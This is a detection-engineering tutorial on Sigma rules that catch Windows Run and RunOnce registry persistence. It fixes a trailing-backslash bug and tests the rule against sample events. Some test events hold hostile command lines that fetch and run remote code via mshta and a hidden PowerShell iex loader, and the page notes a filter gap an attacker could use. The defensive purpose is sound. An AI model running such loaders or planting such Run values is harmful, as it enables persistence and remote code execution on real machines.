---
icon: hunt
title: Run keys
description: Catch Run and RunOnce values that start a program from a user-writable folder or a script host.
badges: ["registry_set", "T1547.001", "filters"]
attack: ["T1547.001"]
---

> [!TIP] Do this
> 1. Match `\CurrentVersion\Run` without a trailing backslash, so one value covers `Run`, `RunOnce` and `RunOnceEx`.
> 2. Alert when the value's data points at a user-writable folder or a script host.
> 3. Exclude named software in a [filter file](/docs/pipelines/filters) that checks the writing process, the value name and the data together.

## Sysmon registry events

A Run value starts its program at every logon. A RunOnce value starts it once and is then deleted. Both exist under `HKCU` and `HKLM`. Sysmon event 13 (`registry_set` in Sigma) records the write: `TargetObject` is the full key and value name, `Details` is the command line stored in it, and `Image` is the process that wrote it.

| Field | Example |
| --- | --- |
| `TargetObject` | `HKU\S-1-5-21-1004336348-1177238915-682003330-1104\Software\Microsoft\Windows\CurrentVersion\Run\OneDriveSync` |
| `Details` | `C:\Users\alice\AppData\Roaming\odsync\odsync.exe` |
| `Image` | `C:\Users\alice\Downloads\invoice.exe` |

Installed software writes to `C:\Program Files`, which needs administrator rights. A Run value that starts something from `AppData`, `Temp`, `C:\Users\Public` or `ProgramData`, or that hands a script to `powershell`, `mshta`, `wscript` or `rundll32`, is the shape SigmaHQ's [Run key image folder rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_susp_run_key_img_folder.yml) and [PowerShell in Run keys rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_powershell_in_run_keys.yml) look for.

## The broken rule

```sigma live targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="6-7"
title: Run key points at a user folder or script host
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\CurrentVersion\Run\'
  selection_path:
    Details|contains:
      - '\AppData\'
      - '\Temp\'
      - '\Users\Public\'
      - '\ProgramData\'
  selection_host:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'wscript'
      - 'rundll32'
  condition: selection_key and (selection_path or selection_host)
level: high
```
```json events
[
  {"_expect": true, "_note": "A dropper registers a payload in AppData under the user's Run key", "EventType": "SetValue", "Image": "C:\\Users\\alice\\Downloads\\invoice.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync", "Details": "C:\\Users\\alice\\AppData\\Roaming\\odsync\\odsync.exe"},
  {"_expect": true, "_note": "An attacker sets a machine-wide RunOnce value that runs a remote HTA with mshta", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\reg.exe", "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\Setup", "Details": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "An attacker stores a hidden PowerShell loader in the user's RunOnce key", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\Update", "Details": "powershell.exe -w hidden -nop -c iex(iwr http://203.0.113.7/s.ps1)"},
  {"_expect": true, "_note": "An attacker runs a VBScript from the Public folder through wscript at every logon", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\reg.exe", "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Telemetry", "Details": "wscript.exe C:\\Users\\Public\\tm.vbs"},
  {"_expect": false, "_note": "The Contoso agent installer registers its tray app from Program Files", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\msiexec.exe", "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\ContosoAgent", "Details": "\"C:\\Program Files\\Contoso\\Agent\\tray.exe\""}
]
```

Two of the four attacks pass. Before reading on, try to find the one character in `selection_key` that lets them through.

## The fix

The trailing backslash in `\CurrentVersion\Run\` requires a separator right after `Run`, so `RunOnce\Setup` never matches. SigmaHQ writes `\CurrentVersion\Run` with no backslash, and a comment in its PowerShell rule notes that this also covers `RunOnce` and `RunOnceEx`.

On the `kusto@microsoft_xdr` tab the broken rule matches nothing at all. Defender keeps the value name in `RegistryValueName`, so the pipeline rewrites the value to `RegistryKey endswith "\CurrentVersion\Run*"`, and Kusto's `endswith` treats `*` as a literal character.

The fixed rule also adds the Group Policy key `Policies\Explorer\Run` and the unexpanded `%AppData%` and `%Temp%` forms that SigmaHQ lists, for `REG_EXPAND_SZ` values stored before expansion. The 32-bit `WOW6432Node` view already matches the first `TargetObject` value.

```sigma live targets="splunk,esql@ecs_windows,kusto@microsoft_xdr" focus="7-10,17-18"
title: Run key points at a user folder or script host
id: 0f6c2a8e-3b5d-4e71-9a24-6d8c1e5b7f30
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains:
      - '\CurrentVersion\Run'
      - '\CurrentVersion\Policies\Explorer\Run'
  selection_path:
    Details|contains:
      - '\AppData\'
      - '\Temp\'
      - '\Users\Public\'
      - '\ProgramData\'
      - '%AppData%'
      - '%Temp%'
  selection_host:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'wscript'
      - 'rundll32'
  condition: selection_key and (selection_path or selection_host)
level: high
```
```json events
[
  {"_expect": true, "_note": "A dropper registers a payload in AppData under the user's Run key", "EventType": "SetValue", "Image": "C:\\Users\\alice\\Downloads\\invoice.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\OneDriveSync", "Details": "C:\\Users\\alice\\AppData\\Roaming\\odsync\\odsync.exe"},
  {"_expect": true, "_note": "An attacker sets a machine-wide RunOnce value that runs a remote HTA with mshta", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\reg.exe", "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\Setup", "Details": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "An attacker stores a hidden PowerShell loader in the user's RunOnce key", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\Update", "Details": "powershell.exe -w hidden -nop -c iex(iwr http://203.0.113.7/s.ps1)"},
  {"_expect": true, "_note": "An attacker stores an unexpanded AppData path so the folder name never appears", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\reg.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Helper", "Details": "%AppData%\\hlp\\hlp.exe"},
  {"_expect": false, "_note": "The Contoso agent installer registers its tray app from Program Files", "EventType": "SetValue", "Image": "C:\\Windows\\System32\\msiexec.exe", "TargetObject": "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\ContosoAgent", "Details": "\"C:\\Program Files\\Contoso\\Agent\\tray.exe\""},
  {"_expect": false, "_note": "Spotify, installed per user, registers itself to start minimised at logon", "EventType": "SetValue", "Image": "C:\\Users\\alice\\AppData\\Roaming\\Spotify\\Spotify.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Spotify", "Details": "\"C:\\Users\\alice\\AppData\\Roaming\\Spotify\\Spotify.exe\" --autostart --minimized"},
  {"_expect": true, "_note": "A dropper names its Run value Spotify to blend in with the real one", "EventType": "SetValue", "Image": "C:\\Users\\alice\\Downloads\\invoice.exe", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1104\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Spotify", "Details": "C:\\Users\\alice\\AppData\\Roaming\\odsync\\odsync.exe"}
]
```
```yaml filter focus="8-11"
title: Per-user Spotify autostart
logsource:
  product: windows
  category: registry_set
filter:
  rules:
    - 0f6c2a8e-3b5d-4e71-9a24-6d8c1e5b7f30 # Run key points at a user folder or script host
  selection:
    Image|endswith: '\AppData\Roaming\Spotify\Spotify.exe'
    TargetObject|endswith: '\CurrentVersion\Run\Spotify'
    Details|endswith: 'Spotify.exe" --autostart --minimized'
  condition: not selection
```

All seven events pass. The filter copies SigmaHQ's `filter_optional_spotify` and requires the writer, the value name and the data to agree, so the dropper that borrows the name still alerts. Every path in it is user-writable, though: a payload saved as `AppData\Roaming\Spotify\Spotify.exe` passes. I would deploy the rule at high severity, keep per-user filters this tight, and send each one to review when the vendor ships a machine-wide installer.

## References

- [SigmaHQ: New RUN Key Pointing to Suspicious Folder](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_susp_run_key_img_folder.yml)
- [SigmaHQ: Suspicious PowerShell In Registry Run Keys](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_powershell_in_run_keys.yml)
- [SigmaHQ: CurrentVersion Autorun Keys Modification](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_asep_reg_keys_modification_currentversion.yml)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [ATT&CK T1547.001: Registry Run Keys / Startup Folder](https://attack.mitre.org/techniques/T1547/001/)
